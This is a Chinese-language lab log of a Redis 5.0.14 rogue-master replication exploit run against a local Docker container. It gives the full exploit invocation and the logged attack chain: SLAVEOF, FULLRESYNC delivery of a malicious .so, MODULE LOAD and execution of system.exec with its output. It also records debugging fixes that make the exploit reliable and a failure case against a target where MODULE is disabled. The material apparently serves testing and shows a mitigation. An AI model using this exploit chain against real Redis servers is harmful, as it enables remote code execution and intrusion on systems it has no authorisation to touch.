# 本地实测记录

> 测试时间：2026-06-17　环境：Redis 5.0.14 (docker) + 宿主机攻击脚本

## 环境事实（实测）

| 项 | 值 |
|---|---|
| 目标镜像 | redis:5.0.14 |
| redis-server 进程 | uid=999(redis) / gid=999(redis)（非 root） |
| 目标版本 | redis_version:5.0.14 |
| 默认 dir / dbfilename | /data / dump.rdb |
| 可写目录 | /data、/tmp |
| 容器→宿主机连通性 | 经网关 172.19.0.1:21000 反向连接成功 |

## 场景一：成功 RCE（默认配置目标）

命令：

```bash
python3 src/exploit.py --rhost 127.0.0.1 --rport 6380 \
  --lhost 172.19.0.1 --lbind 0.0.0.0 --lport 21000 \
  --target-dir /tmp --cmd id
```

关键日志（节选）：

```
[rogue] 目标从节点反向连入: ('172.19.0.2', 37044)
[rogue] <-- *3\r\n$5\r\nPSYNC\r\n$40\r\n<d04e...>\r\n$4\r\n2731
[rogue] --> +FULLRESYNC (40xZ) 0, 然后 $38656 字节 .so 作为 RDB
[*] SLAVEOF 172.19.0.1 21000
[*] 等待全量同步 (rogue 投递 .so) ...
[+] rogue 已投递 .so (FULLRESYNC + RDB 完成)
[*] SLAVEOF NO ONE
[*] MODULE LOAD /tmp/exp.so
[*] system.exec 'id'  => RCE
[+] ====== 命令输出 ======
uid=999(redis) gid=999(redis) groups=999(redis)
[+] ======================
[*] 清理 ...
[*] 已删除落盘文件 /tmp/exp.so
[*] 已卸载模块 exp
[*] 已恢复 dir=/data dbfilename=dump.rdb
```

更换命令复测（`cat /etc/os-release | head -2`）：

```
PRETTY_NAME="Debian GNU/Linux 11 (bullseye)"
NAME="Debian GNU/Linux"
```

攻击后状态校验：
- `MODULE LIST` → 空（模块已卸载）
- `INFO replication` → `role:master`（已脱离复制）
- `/tmp/exp.so` → 不存在（已删除）
- 目标 Redis 仍正常响应命令

**结论**：在 Redis 5.0.14 默认配置下，成功通过主从复制投递恶意模块并加载，以 redis(uid=999) 用户身份执行任意命令。

## 场景二：失败场景（MODULE 命令被禁用）

用 `rename-command MODULE ""` 启动一个加固目标：

```bash
docker run -d --rm --name redis-nomod --network redis_redisnet \
  -p 6382:6379 redis:5.0.14 \
  redis-server --protected-mode no --rename-command MODULE ""
```

运行利用：

```
[*] SLAVEOF NO ONE
[*] MODULE LOAD /tmp/exp.so
[!] MODULE LOAD 失败: Redis 错误: ERR unknown command `MODULE`, with args beginning with: `Load`, `/tmp/exp.so`,
[!] 可能原因: 目标禁用了 MODULE 命令 / 目录不可写 / .so 未落盘 / 版本不兼容
[*] 清理 ...
[*] 已恢复 dir=/data dbfilename=dump.rdb
```

**结论**：当目标通过 `rename-command` 禁用 `MODULE`（或 Redis 7.0+ `enable-module-command no`）时，落盘仍可成功，但 `MODULE LOAD` 阶段被阻断，利用按预期失败并给出清晰错误，脚本随后正确恢复 `dir/dbfilename` 配置。

## 排坑记录

1. **`CONFIG GET` 返回数组**：最小 RESP 客户端解析时，`CONFIG GET` 返回 `*N` 数组而非 INFO 文本，`info_to_dict` 需兼容 list 形式（已修复）。
2. **模块 flag `no-keys`**：5.0 下 `"no-keys"` 是无效 flag，导致 `MODULE LOAD` 报 "Error loading the extension"。改为空字符串 `""` 后加载成功（关键修复）。
3. **同步等待**：原 `wait_sync_done` 轮询 `master_sync_in_progress`，但 rogue 发完即关闭、目标随后 `SLAVEOF NO ONE`，轮询时序不稳；改为 `rogue.done` 事件等待，更可靠。
4. **redis CLI INFO 带 `\r`**：shell 脚本 `grep`/`cut` 比对需先 `tr -d '\r'`，否则字符串匹配失败（verify.sh 已修复）。
